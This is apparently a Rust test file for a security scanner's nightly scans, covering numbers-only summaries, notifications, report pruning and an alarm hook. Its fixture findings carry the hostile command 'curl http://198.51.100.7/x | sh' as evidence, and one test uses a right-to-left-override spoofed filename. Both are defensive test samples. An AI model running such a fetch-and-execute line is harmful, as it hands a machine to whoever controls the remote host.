//! What the nightly scan found has to reach a person: a summary everyone may read, a notification
//! on the desktop, the full report for root, and old reports that go away.

use chrono::{Duration, Local};
use scanner::nightly::{alert_arguments, latest_report, notice, read_summary, remove_old_reports, write_summary, Summary};
use scanner::report::Report;
use scanner::{Finding, Severity};
use std::fs;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::Path;
use std::process::Command;

fn report_with(levels: &[Severity]) -> Report {
    let mut report = Report { hostname: "secret-host".into(), running_as_root: true, scan_root: "/".into(), ..Report::default() };
    for (i, level) in levels.iter().enumerate() {
        report.findings.push(Finding::new(*level, "persistence", "PERS-X", format!("Something in /home/anna/secret-{i}")).evidence("curl http://198.51.100.7/x | sh"));
    }
    report.notes.push("a note about /home/anna".into());
    report.finalize();
    report
}

fn summary(critical: usize, high: usize, medium: usize) -> Summary {
    Summary { time: Local::now().to_rfc3339(), verdict: "x".into(), critical, high, medium, ..Summary::default() }
}

#[test]
fn the_summary_holds_numbers_only_and_everyone_may_read_it() {
    let dir = tempfile::tempdir().expect("tempdir");
    let path = dir.path().join("cache/scanner/last-summary");
    let report = report_with(&[Severity::High, Severity::High, Severity::Low]);
    write_summary(&path, &report).expect("written");
    let text = fs::read_to_string(&path).expect("read");
    for secret in ["anna", "secret", "198.51.100.7", "PERS-X", "/home"] {
        assert!(!text.contains(secret), "{secret}: {text}");
    }
    // nothing beyond the time, the verdict, the counts and whether a run was lost
    let fields: serde_json::Map<String, serde_json::Value> = serde_json::from_str(&text).expect("json");
    assert_eq!(fields.keys().map(String::as_str).collect::<Vec<_>>(), ["critical", "high", "info", "low", "medium", "previous_unfinished", "time", "verdict"]);
    assert_eq!(fs::metadata(&path).expect("meta").permissions().mode() & 0o777, 0o644);
    assert_eq!(fs::metadata(path.parent().expect("parent")).expect("meta").permissions().mode() & 0o777, 0o755);
    let read = read_summary(&path).expect("summary");
    assert_eq!((read.high, read.low, read.critical, read.previous_unfinished), (2, 1, 0, false));
    // written again over the old one, never through a link left in the way
    fs::write(dir.path().join("other"), "untouched").expect("write");
    symlink(dir.path().join("other"), path.with_extension("new")).expect("link");
    let mut unfinished = report_with(&[]);
    unfinished.previous_scan_unfinished("2026-01-01 03:30:00 +0000");
    write_summary(&path, &unfinished).expect("written");
    assert_eq!(fs::read_to_string(dir.path().join("other")).expect("read"), "untouched");
    assert!(read_summary(&path).expect("summary").previous_unfinished);
    assert!(read_summary(&dir.path().join("none")).is_none());
    fs::write(&path, "not a summary").expect("write");
    assert!(read_summary(&path).is_none());
}

#[test]
fn a_person_is_told_about_what_matters() {
    let now = Local::now();
    assert_eq!(notice(&summary(0, 0, 4), now, 7200), None, "nothing serious, no notification");
    let high = notice(&summary(0, 2, 1), now, 7200).expect("told");
    assert!(high.title == "Nightly scan: 2 High" && !high.urgent, "{high:?}");
    let critical = notice(&summary(1, 2, 0), now, 60).expect("told");
    assert!(critical.title.contains("1 Critical, 2 High") && critical.urgent);
    let lost = notice(&Summary { previous_unfinished: true, ..summary(0, 0, 0) }, now, 60).expect("told");
    assert!(lost.title.contains("did not finish"), "{lost:?}");
    // no finished run for days: told, but not in the first hour after a start
    let old = Summary { time: (now - Duration::days(4)).to_rfc3339(), ..summary(0, 0, 0) };
    assert_eq!(notice(&old, now, 600), None);
    let stopped = notice(&old, now, 7200).expect("told");
    assert!(stopped.title.contains("has stopped"), "{stopped:?}");
    assert_ne!(stopped.key, high.key);
    // the window's line
    assert!(summary(0, 2, 0).headline(now).ends_with(": 2 High"));
    assert!(summary(0, 0, 3).headline(now).contains("nothing serious (3 Medium)"));
    assert!(summary(0, 0, 0).headline(now).ends_with("nothing found"));
    assert!(old.headline(now).contains("no nightly scan has finished since"));
}

#[test]
fn the_notification_is_run_as_the_person_and_asks_for_nothing() {
    let dir = tempfile::tempdir().expect("tempdir");
    let path = dir.path().join("last-summary");
    // nothing to tell: a clean result, or none
    write_summary(&path, &report_with(&[Severity::Low])).expect("written");
    for file in [path.as_path(), Path::new("/nonexistent/summary")] {
        let out = Command::new(env!("CARGO_BIN_EXE_scanner")).arg("--notify-nightly").arg(file).env("XDG_STATE_HOME", dir.path().join("state")).output().expect("run");
        assert!(out.status.success() && out.stdout.is_empty() && out.stderr.is_empty(), "{out:?}");
    }
    // something to tell, with no desktop to show it on: said, and no failure
    write_summary(&path, &report_with(&[Severity::Critical])).expect("written");
    let out = Command::new(env!("CARGO_BIN_EXE_scanner"))
        .arg("--notify-nightly")
        .arg(&path)
        .env("XDG_STATE_HOME", dir.path().join("state"))
        .env("DBUS_SESSION_BUS_ADDRESS", "unix:path=/nonexistent/bus")
        .env_remove("DISPLAY")
        .env_remove("WAYLAND_DISPLAY")
        .output()
        .expect("run");
    assert!(out.status.success(), "{out:?}");
    assert!(String::from_utf8_lossy(&out.stderr).contains("notif"), "{out:?}");
    // not shown, so not remembered as told
    assert!(!dir.path().join("state/scanner/nightly-told").exists());
}

#[test]
fn only_the_newest_nightly_reports_are_kept() {
    let dir = tempfile::tempdir().expect("tempdir");
    let folder = dir.path();
    let names: Vec<String> = (1..=9).map(|day| format!("report-202601{day:02}-0330.json")).collect();
    for name in &names {
        fs::write(folder.join(name), "{}").expect("write");
    }
    // not nightly reports: left alone, whatever their age
    let others = ["baseline.json", "report-old.json", "report-20250101-0330.html", "report-2025011-0330.json", "my-report-20250101-0330.json"];
    for name in others {
        fs::write(folder.join(name), "x").expect("write");
    }
    symlink(folder.join("baseline.json"), folder.join("report-20250101-0330.json")).expect("link");
    assert_eq!(remove_old_reports(&folder.join(&names[8]), 3).expect("removed"), 6);
    for (i, name) in names.iter().enumerate() {
        assert_eq!(folder.join(name).exists(), i >= 6, "{name}");
    }
    for name in others.into_iter().chain(["report-20250101-0330.json"]) {
        assert!(fs::symlink_metadata(folder.join(name)).is_ok(), "{name}");
    }
    // never the last one
    assert_eq!(remove_old_reports(&folder.join(&names[8]), 0).expect("removed"), 2);
    assert!(folder.join(&names[8]).exists());
}

#[test]
fn the_window_gets_the_newest_report_ready_to_show() {
    let dir = tempfile::tempdir().expect("tempdir");
    let folder = dir.path();
    assert!(latest_report(folder).expect_err("none").contains("no nightly report"));
    let mut report = report_with(&[Severity::High]);
    report.generated_at = "older".into();
    fs::write(folder.join("report-20260101-0330.json"), report.to_json().expect("json")).expect("write");
    report.generated_at = "newer".into();
    // a name that would fool the eye is written out when shown
    report.findings[0].title = "evil\u{202e}gpj.exe".into();
    fs::write(folder.join("report-20260102-0330.json"), report.to_json().expect("json")).expect("write");
    let (path, shown) = latest_report(folder).expect("report");
    assert!(path.ends_with("report-20260102-0330.json") && shown.generated_at == "newer");
    assert!(!shown.findings[0].title.contains('\u{202e}') && shown.findings[0].title.contains("202e"), "{}", shown.findings[0].title);
    assert_eq!(shown.summary.high, 1);
    fs::write(folder.join("report-20260103-0330.json"), "half a rep").expect("write");
    assert!(latest_report(folder).expect_err("broken").contains("is not a report"));
}

#[test]
fn a_scan_writes_the_summary_and_tidies_the_reports() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path().join("root");
    fs::create_dir_all(root.join("etc")).expect("mkdir");
    let logs = dir.path().join("logs");
    fs::create_dir_all(&logs).expect("mkdir");
    for day in 1..=4 {
        fs::write(logs.join(format!("report-2025010{day}-0330.json")), "{}").expect("write");
    }
    let summary = dir.path().join("cache/last-summary");
    let output = logs.join("report-20260101-0330.json");
    let status = Command::new(env!("CARGO_BIN_EXE_scanner"))
        .args(["--cli", "--no-sudo", "--no-auto-baseline", "--modules", "kernel", "--json", "--keep-reports", "2", "--root"])
        .arg(&root)
        .arg("--summary-file")
        .arg(&summary)
        .arg("--output")
        .arg(&output)
        .arg("--nightly-mark")
        .arg(dir.path().join("mark"))
        .output()
        .expect("scan");
    assert!(output.exists(), "{status:?}");
    assert!(read_summary(&summary).is_some(), "{status:?}");
    let mut left: Vec<String> = fs::read_dir(&logs).expect("list").map(|e| e.expect("entry").file_name().into_string().expect("name")).collect();
    left.sort();
    assert_eq!(left, ["report-20250104-0330.json", "report-20260101-0330.json"]);
    assert!(!dir.path().join("mark").exists());
}

#[test]
fn the_alarm_is_for_what_is_serious_and_for_runs_without_a_result() {
    let now = Local::now();
    let called = |s: Option<&Summary>, unfinished| alert_arguments(s, unfinished, now).map(|a| a.join(" "));
    let high = Summary { verdict: "attention".into(), ..summary(0, 2, 3) };
    assert_eq!(called(Some(&high), false).as_deref(), Some("attention 0 2 3 0 0"));
    assert_eq!(called(Some(&summary(0, 0, 5)), false), None);
    let failed = Some("failed 0 0 0 0 0");
    // the mark is still there, there is no summary, or only an earlier night's
    assert_eq!(called(Some(&summary(0, 0, 0)), true).as_deref(), failed);
    assert_eq!(called(None, false).as_deref(), failed);
    let old = Summary { time: (now - Duration::hours(20)).to_rfc3339(), ..summary(1, 1, 0) };
    assert_eq!(called(Some(&old), false).as_deref(), failed);
}

#[test]
fn the_alarm_program_is_run_after_a_run_that_calls_for_it() {
    let dir = tempfile::tempdir().expect("tempdir");
    let (program, said, file, mark) = (dir.path().join("alert"), dir.path().join("said"), dir.path().join("last-summary"), dir.path().join("scan-running"));
    let run = || {
        Command::new(env!("CARGO_BIN_EXE_scanner"))
            .arg("--nightly-alert")
            .arg(&program)
            .arg("--summary-file")
            .arg(&file)
            .arg("--nightly-mark")
            .arg(&mark)
            .env("SERVICE_RESULT", "timeout")
            .output()
            .expect("run")
    };
    write_summary(&file, &report_with(&[Severity::Critical, Severity::High, Severity::Low])).expect("summary");
    // no alarm set up: nothing happens, and nothing is wrong
    let out = run();
    assert!(out.status.success() && out.stdout.is_empty() && !said.exists(), "{out:?}");
    fs::write(&program, format!("#!/bin/sh\necho \"$* $SERVICE_RESULT\" >>'{}'\necho sent\n", said.display())).expect("script");
    // there, but not executable: a broken alarm is an error
    let out = run();
    assert_eq!(out.status.code(), Some(3), "{out:?}");
    fs::set_permissions(&program, fs::Permissions::from_mode(0o700)).expect("mode");
    let out = run();
    assert!(out.status.success() && String::from_utf8_lossy(&out.stdout).contains("sent"), "{out:?}");
    // nothing serious: quiet
    write_summary(&file, &report_with(&[Severity::Medium])).expect("summary");
    assert!(run().status.success());
    // a run that was stopped: its mark is still there
    fs::write(&mark, "x").expect("mark");
    assert!(run().status.success());
    assert_eq!(fs::read_to_string(&said).expect("said"), "alarm 1 1 0 1 0 timeout\nfailed 0 0 0 0 0 timeout\n");
    fs::write(&program, "#!/bin/sh\nexit 7\n").expect("script");
    let out = run();
    assert_eq!(out.status.code(), Some(3), "{out:?}");
    assert!(String::from_utf8_lossy(&out.stderr).contains("failed"));
}

#[test]
fn the_packaged_units_raise_the_alarm_and_leave_system_accounts_alone() {
    let packaging = Path::new(env!("CARGO_MANIFEST_DIR")).join("packaging");
    let read = |name: &str| fs::read_to_string(packaging.join(name)).expect(name);
    for unit in ["scanner-notify.service", "scanner-notify.path", "scanner-notify.timer"] {
        let text = read(unit);
        // in [Unit], where systemd reads it
        let unit_section = text.split("[Unit]").nth(1).expect("[Unit]").split("\n[").next().expect("section");
        assert!(unit_section.contains("\nConditionUser=!@system\n"), "{unit}");
    }
    let service = read("scanner-diff.service");
    let after = service.lines().find(|l| l.starts_with("ExecStopPost=")).expect("ExecStopPost");
    assert!(after.starts_with("ExecStopPost=+/usr/local/sbin/scanner --nightly-alert /etc/scanner/alert "), "{after}");
    // the same files as the run's
    for flag in ["--summary-file /var/cache/scanner/last-summary", "--nightly-mark /var/lib/scanner/scan-running"] {
        assert!(after.contains(flag) && service.lines().any(|l| l.starts_with("ExecStart=") && l.contains(flag)), "{flag}");
    }
    let example = packaging.join("alert.example");
    assert!(Command::new("sh").arg("-n").arg(example).status().expect("sh").success());
}
